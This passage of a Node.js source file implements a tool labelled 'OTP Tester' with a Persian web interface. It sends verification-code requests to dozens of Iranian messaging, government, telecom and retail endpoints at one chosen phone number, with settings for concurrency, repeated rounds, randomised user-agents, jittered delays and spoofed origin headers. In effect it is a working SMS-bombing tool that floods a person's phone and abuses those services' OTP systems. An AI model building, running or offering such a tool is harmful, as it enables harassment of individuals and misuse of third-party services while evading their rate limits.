  s('ahura', 'اهورا', 'خدمات', 'POST', 'https://ahura.ir/api/v1/auth/otp', B()),

  /* ---------- پیام‌رسان ---------- */
  s('gap', 'گپ', 'پیام‌رسان', 'GET', 'https://core.gap.im/v1/user/add.json?mobile=%2B{{p98n}}'),
  s('bale', 'بله', 'پیام‌رسان', 'POST', 'https://ble.ir/api/v1/auth/send-code', P('{{p98}}')),
  s('eitaa', 'ایتا', 'پیام‌رسان', 'POST', 'https://eitaa.com/api/auth/send-code', P('{{p98}}')),
  s('rubika', 'روبیکا', 'پیام‌رسان', 'POST', 'https://api.rubika.ir/v1/auth/send-code', P('{{p98}}')),
  s('soroush', 'سروش', 'پیام‌رسان', 'POST', 'https://splus.ir/api/auth/send-code', P('{{p98}}')),
  s('igap', 'آی‌گپ', 'پیام‌رسان', 'POST', 'https://api.igap.net/v1/auth/send-code', P('{{p98}}')),
  s('shad', 'شاد', 'پیام‌رسان', 'POST', 'https://shad.ir/api/auth/otp', B()),
  s('bisphone', 'بیسفون', 'پیام‌رسان', 'POST', 'https://bisphone.com/api/v1/auth/otp', B()),
  s('bayan', 'بیان', 'پیام‌رسان', 'POST', 'https://bayan.ir/api/v1/auth/otp', B()),

  /* ---------- دولتی ---------- */
  s('mygov', 'دولت هوشمند', 'دولتی', 'POST', 'https://my.gov.ir/api/v1/auth/otp', B()),
  s('post', 'پست', 'دولتی', 'POST', 'https://post.ir/api/v1/auth/otp', B()),
  s('epolice', 'پلیس', 'دولتی', 'POST', 'https://epolice.ir/api/v1/auth/otp', B()),

  /* ---------- سایر ---------- */
  s('shavaz', 'شواز', 'سایر', 'POST', 'https://apiwebsite.shavaz.com/Auth/SendConfirmCode', B()),
  s('digikalamag', 'دیجی‌کالا مگ', 'سایر', 'POST', 'https://www.digikala.com/api/v1/auth/otp', B()),
  s('bashgah', 'باشگاه', 'سایر', 'POST', 'https://bashgah.com/api/v1/auth/otp', B()),
  s('footballi', 'فوتبالی', 'سایر', 'POST', 'https://footballi.net/api/v1/auth/otp', B()),
  s('tarafdari', 'طرفداری', 'سایر', 'POST', 'https://www.tarafdari.com/api/v1/auth/otp', B()),
  s('yektanet', 'یکتانت', 'سایر', 'POST', 'https://yektanet.com/api/v1/auth/otp', B()),
  s('sanjagh', 'سنجاق', 'سایر', 'POST', 'https://sanjagh.pro/api/v1/auth/otp', B()),
  s('digiboom', 'دیجی‌بوم', 'سایر', 'POST', 'https://digiboom.ir/api/v1/auth/otp', B()),
  s('abrisham', 'ابریشم', 'سایر', 'POST', 'https://abrisham.ir/api/v1/auth/otp', B()),
  s('irancell', 'ایرانسل', 'سایر', 'POST', 'https://www.irancell.ir/api/v1/auth/otp', B()),
  s('mci', 'همراه اول', 'سایر', 'POST', 'https://www.mci.ir/api/v1/auth/otp', B()),
  s('rightel', 'رایتل', 'سایر', 'POST', 'https://www.rightel.ir/api/v1/auth/otp', B())
];
const PAGE = `<!doctype html>
<html lang="fa" dir="rtl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>OTP Tester</title>
<style>
:root{--bg:#0d1117;--panel:#161b22;--line:#262d38;--txt:#e6edf3;--dim:#8b949e;--ok:#3fb950;--bad:#f85149;--warn:#d29922;--acc:#2f81f7}
*{box-sizing:border-box}
body{margin:0;font:15px/1.6 system-ui,Tahoma,sans-serif;background:var(--bg);color:var(--txt)}
header{padding:26px 20px 10px;max-width:980px;margin:0 auto}
h1{margin:0;font-size:23px}.sub{margin:4px 0 0;color:var(--dim);font-size:13px}
main{max-width:980px;margin:0 auto;padding:0 20px 60px}
.panel{background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:18px;margin:18px 0}
label{display:block;font-size:13px;color:var(--dim);margin-bottom:6px}
input{width:100%;padding:11px 12px;border-radius:8px;border:1px solid var(--line);background:#0b0f14;color:var(--txt);font-size:15px}
input:focus{outline:none;border-color:var(--acc)}
.row{display:flex;align-items:center;gap:10px;margin-top:14px;flex-wrap:wrap}
.row label{margin:0}.row input[type=number]{width:80px}
button{border-radius:8px;border:1px solid var(--line);padding:9px 16px;font-size:14px;cursor:pointer;background:transparent;color:var(--txt)}
button:hover{border-color:var(--dim)}
.primary{width:100%;margin-top:16px;background:var(--acc);border-color:var(--acc);font-weight:600;padding:12px}
.primary:disabled{opacity:.5}
.ghost{font-size:13px;padding:7px 12px}
.ghost:disabled{opacity:.4;cursor:default}
.count{color:var(--dim);font-size:13px;margin-inline-start:auto}
.msg{margin:10px 0 0;font-size:13px;min-height:18px}.msg.err{color:var(--bad)}
.list{display:grid;grid-template-columns:repeat(auto-fill,minmax(185px,1fr));gap:8px}
.item{display:flex;align-items:center;gap:9px;background:var(--panel);border:1px solid var(--line);border-radius:9px;padding:10px 12px;cursor:pointer;font-size:14px}
.item input{width:16px;height:16px;accent-color:var(--acc);margin:0}
.item .cap{color:var(--warn);font-size:10px}
.group{grid-column:1/-1;padding:12px 0 2px;font-size:13px;color:var(--dim);font-weight:600}
.results{margin-top:30px}.results h2{font-size:18px}.summary{color:var(--dim);font-size:13px}
table{width:100%;border-collapse:collapse;margin:12px 0;font-size:13px}
th,td{text-align:right;padding:8px 10px;border-bottom:1px solid var(--line);vertical-align:top}
th{color:var(--dim);font-weight:500;font-size:12px}
td.body{color:var(--dim);word-break:break-all;max-width:340px}
td.n{color:var(--dim);width:40px}
.ok{color:var(--ok);font-weight:600}.bad{color:var(--bad);font-weight:600}.net{color:var(--warn);font-weight:600}
</style></head>
<body>
<header><h1>OTP Tester</h1><p class="sub">تست ارسال پیامک کد تأیید روی سرویس‌های ایرانی</p></header>
<main>
<section class="panel">
<label for="phone">شماره موبایل تست</label>
<input id="phone" inputmode="numeric" placeholder="09121234567" autocomplete="off">
<div class="row"><label for="delay">فاصله (ثانیه)</label><input id="delay" type="number" min="0" max="30" step="0.5" value="0.8"></div>
<div class="row"><label for="conc">همزمانی</label><input id="conc" type="number" min="1" max="30" value="6"></div>
<div class="row"><label for="rounds">تکرار هر سرویس</label><input id="rounds" type="number" min="1" max="10" value="1"></div>
<div class="row"><button id="all" class="ghost" type="button">انتخاب همه</button><button id="none" class="ghost" type="button">هیچ‌کدام</button><span id="count" class="count">۰ انتخاب</span></div>
<button id="run" class="primary" type="button">شروع تست</button>
<div class="row"><button id="stop" class="ghost" type="button" disabled>توقف</button></div>
<p id="msg" class="msg"></p>
</section>
<section id="list" class="list"></section>
<section id="results" class="results" hidden>
<h2>نتیجه</h2><p id="summary" class="summary"></p>
<table><thead><tr><th class="n">#</th><th>سرویس</th><th>کد</th><th>زمان</th><th>پاسخ</th></tr></thead><tbody id="rows"></tbody></table>
<button id="copy" class="ghost" type="button">کپی JSON</button>
</section>
</main>
<script>
var $=function(q){return document.querySelector(q)};
var fa=function(n){return String(n).replace(/\\d/g,function(d){return '۰۱۲۳۴۵۶۷۸۹'[d]})};
var esc=function(x){return String(x).replace(/[<>&]/g,function(c){return({'<':'&lt;','>':'&gt;','&':'&amp;'})[c]})};
function updateCount(){var n=document.querySelectorAll('.item input:checked').length;$('#count').textContent=fa(n)+' انتخاب'}
fetch('/api/services').then(function(r){return r.json()}).then(function(list){
  var groups={};
  list.forEach(function(x){(groups[x.category]=groups[x.category]||[]).push(x)});
  var wrap=document.createDocumentFragment();
  Object.keys(groups).forEach(function(cat){
    var h=document.createElement('div');h.className='group';h.textContent=cat;wrap.appendChild(h);
    groups[cat].forEach(function(x){
      var el=document.createElement('label');el.className='item';
      el.innerHTML='<input type="checkbox" value="'+x.id+'" checked><span>'+esc(x.name)+'</span>'+(x.captcha?'<span class="cap">کپچا</span>':'');
      el.querySelector('input').addEventListener('change',updateCount);
      wrap.appendChild(el);
    });
  });
  $('#list').appendChild(wrap);updateCount();
});
$('#all').onclick=function(){document.querySelectorAll('.item input').forEach(function(i){i.checked=true});updateCount()};
$('#none').onclick=function(){document.querySelectorAll('.item input').forEach(function(i){i.checked=false});updateCount()};
$('#run').onclick=function(){
  var msg=$('#msg');msg.className='msg';msg.textContent='';
  var ids=Array.prototype.map.call(document.querySelectorAll('.item input:checked'),function(i){return i.value});
  if(!ids.length){msg.className='msg err';msg.textContent='حداقل یک سرویس انتخاب کن.';return}
  $('#run').disabled=true;$('#stop').disabled=false;
  $('#results').hidden=false;$('#rows').innerHTML='';$('#summary').textContent='در حال ارسال…';
  fetch('/api/jobs',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({
    phone:$('#phone').value,
    ids:ids,
    delay:Number($('#delay').value)*1000,
    concurrency:Number($('#conc').value),
    rounds:Number($('#rounds').value)
  })})
  .then(function(r){return r.json().then(function(d){if(!r.ok)throw new Error(d.error||'خطا');return d})})
  .then(function(d){
    $('#stop').onclick=function(){fetch('/api/jobs/'+d.jobId+'/cancel',{method:'POST'});$('#stop').disabled=true};
    var last=0;
    function poll(){
      return fetch('/api/jobs/'+d.jobId).then(function(r){return r.json()}).then(function(job){
        job.results.slice(last).forEach(function(r){
          var tr=document.createElement('tr');
          var cls=r.ok?'ok':(r.network?'net':'bad');
          var code=r.network?'شبکه':(r.status||'—');
          tr.innerHTML='<td class="n">'+fa(r.seq)+'</td><td>'+esc(r.name)+'</td><td class="'+cls+'">'+code+'</td><td>'+fa(r.ms)+'ms</td><td class="body">'+(esc(r.body)||'—')+'</td>';
          $('#rows').appendChild(tr);
        });
        last=job.results.length;
        $('#summary').textContent=fa(job.sent)+' از '+fa(job.total)+' ارسال شد — موفق: '+fa(job.ok)+' / خطای شبکه: '+fa(job.network);
        if(job.done){
          $('#stop').disabled=true;
          $('#copy').onclick=function(){navigator.clipboard.writeText(JSON.stringify(job.results,null,2))};
          return;
        }
        return new Promise(function(res){setTimeout(res,1000)}).then(poll);
      });
    }
    return poll();
  })
  .catch(function(e){msg.className='msg err';msg.textContent=e.message})
  .finally(function(){$('#run').disabled=false;$('#stop').disabled=true});
};
</script>
</body></html>`;

const jobs = new Map();
const json = (res, code, obj) => { res.writeHead(code, { 'content-type': 'application/json; charset=utf-8' }); res.end(JSON.stringify(obj)); };

function normalize(raw) {
  let d = String(raw || '').replace(/\D/g, '');
  if (d.startsWith('0098')) d = d.slice(4);
  else if (d.length === 12 && d.startsWith('98')) d = d.slice(2);
  if (d.length === 10 && d.startsWith('9')) d = '0' + d;
  if (!/^09\d{9}$/.test(d)) return null;
  const p10 = d.slice(1);
  return { p0: d, p10, p98: '+98' + p10, p98n: '98' + p10 };
}

function fill(v, p) {
  if (typeof v === 'string') return v.replace(/\{\{(p0|p10|p98|p98n)\}\}/g, (_, k) => p[k]);
  if (Array.isArray(v)) return v.map(x => fill(x, p));
  if (v && typeof v === 'object') return Object.fromEntries(Object.entries(v).map(([k, x]) => [k, fill(x, p)]));
  return v;
}

const sleep = ms => new Promise(r => setTimeout(r, ms));

async function runOne(svc, phone, attempt = 0) {
  const url = fill(svc.url, phone);
  const body = svc.body ? JSON.stringify(fill(svc.body, phone)) : undefined;
  const origin = (() => { try { return new URL(url).origin; } catch { return 'https://www.google.com'; } })();
  const started = Date.now();
  try {
    const res = await fetch(url, {
      method: svc.method,
      headers: {
        'user-agent': pickUA(),
        accept: 'application/json, text/plain, */*',
        'accept-language': 'fa-IR,fa;q=0.9,en;q=0.8',
        origin,
        referer: origin + '/',
        'sec-fetch-site': 'cross-site',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        ...(body ? J : {}),
        ...(svc.headers || {})
      },
      body,
      signal: AbortSignal.timeout(svc.timeout || TIMEOUT),
      redirect: 'follow'
    });
    const text = (await res.text().catch(() => '')).replace(/\s+/g, ' ').slice(0, 400);
    const ok = res.status >= 200 && res.status < 300;
    return { id: svc.id, name: svc.name, status: res.status, ok, network: false, ms: Date.now() - started, body: text };
  } catch (e) {
    if (attempt < 1) { await sleep(500); return runOne(svc, phone, attempt + 1); }
    return { id: svc.id, name: svc.name, status: 0, ok: false, network: true, ms: Date.now() - started, body: String(e?.name || e).slice(0, 120) };
  }
}

async function runJob(job, phone, ids, delay, concurrency, rounds) {
  const list = SERVICES.filter(x => ids.includes(x.id));
  const queue = [];
  for (let r = 0; r < rounds; r++) queue.push(...list);
  job.total = Math.min(queue.length, MAX_TASKS);

  let cursor = 0;
  let seq = 0;
  const worker = async () => {
    while (cursor < queue.length) {
      if (job.cancelled || job.results.length >= MAX_TASKS) return;
      const svc = queue[cursor++];
      const n = ++seq;
      const r = await runOne(svc, phone);
      if (job.cancelled) return;
      r.seq = n;
      job.results.push(r);
      if (cursor < queue.length && delay) await sleep(delay * (0.6 + Math.random() * 0.8));
    }
  };
  const n = Math.max(1, Math.min(concurrency, queue.length || 1));
  await Promise.all(Array.from({ length: n }, worker));
  job.status = job.cancelled ? 'cancelled' : 'done';
}

setInterval(() => {
  const now = Date.now();
  for (const [id, job] of jobs) if (now - job.createdAt > JOB_TTL) jobs.delete(id);
}, 60_000).unref();

http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://localhost');

  if (url.pathname === '/healthz') return json(res, 200, { ok: true, services: SERVICES.length });
  if (url.pathname === '/') { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); return res.end(PAGE); }
  if (url.pathname === '/api/services') return json(res, 200, SERVICES.map(({ id, name, category, captcha }) => ({ id, name, category, captcha })));

  if (url.pathname === '/api/jobs' && req.method === 'POST') {
    let raw = '';
    for await (const chunk of req) { raw += chunk; if (raw.length > 2e5) break; }
    let payload = {};
    try { payload = JSON.parse(raw || '{}'); } catch { return json(res, 400, { error: 'invalid json' }); }
    const phone = normalize(payload.phone);
    if (!phone) return json(res, 400, { error: 'شماره معتبر نیست (مثال: 09121234567)' });
    const ids = Array.isArray(payload.ids) && payload.ids.length ? payload.ids : SERVICES.map(x => x.id);
    const delay = Math.min(Math.max(Number(payload.delay) || 0, 0), 30000);
    const concurrency = Math.min(Math.max(Number(payload.concurrency) || CONCURRENCY, 1), 30);
    const rounds = Math.min(Math.max(Number(payload.rounds) || 1, 1), 10);
    const job = { id: randomUUID(), status: 'running', results: [], total: ids.length * rounds, cancelled: false, createdAt: Date.now() };
    jobs.set(job.id, job);
    runJob(job, phone, ids, delay, concurrency, rounds).catch(() => { job.status = 'error'; });
    return json(res, 202, { jobId: job.id, planned: job.total });
  }

  const m = url.pathname.match(/^\/api\/jobs\/([\w-]+)(\/cancel)?$/);
  if (m) {
    const job = jobs.get(m[1]);
    if (!job) return json(res, 404, { error: 'not found' });
    if (m[2] && req.method === 'POST') { job.cancelled = true; return json(res, 200, { ok: true }); }
    if (req.method === 'GET') {
      const ok = job.results.filter(r => r.ok).length;
      const net = job.results.filter(r => r.network).length;
      return json(res, 200, {
        status: job.status,
        done: job.status !== 'running',
        cancelled: job.cancelled,
        total: job.total,
        sent: job.results.length,
        ok,
        network: net,
        results: job.results
      });
    }
  }

  json(res, 404, { error: 'not found' });
}).listen(PORT, () => console.log('listening on :' + PORT + ' | services: ' + SERVICES.length));
